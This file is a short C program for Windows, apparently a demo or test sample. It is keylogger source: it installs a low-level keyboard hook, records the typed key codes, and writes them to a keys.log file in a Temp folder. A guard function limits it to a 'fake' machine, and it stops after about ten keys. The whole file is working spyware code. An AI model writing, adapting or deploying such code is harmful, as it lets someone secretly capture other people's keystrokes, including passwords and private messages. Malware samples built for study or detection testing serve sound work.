#include "guard.h"

static char typed[4096];
static HHOOK hook;

static void save(void) {
    HANDLE file = CreateFileA("C:\\Users\\demo\\AppData\\Local\\Temp\\keys.log", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    DWORD count;
    WriteFile(file, typed, (DWORD)strlen(typed), &count, NULL);
    CloseHandle(file);
}

static LRESULT CALLBACK on_key(int code, WPARAM kind, LPARAM data) {
    KBDLLHOOKSTRUCT *key = (KBDLLHOOKSTRUCT *)data;
    size_t used = strlen(typed);
    if (code == HC_ACTION && kind == WM_KEYDOWN && used < sizeof typed - 2) typed[used] = (char)key->vkCode;
    if (used == 10) { save(); PostQuitMessage(0); }
    return CallNextHookEx(hook, code, kind, data);
}

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    hook = SetWindowsHookExA(WH_KEYBOARD_LL, on_key, GetModuleHandleA(NULL), 0);
    MSG message;
    while (GetMessageA(&message, NULL, 0, 0) > 0) DispatchMessageA(&message);
    return 0;
}
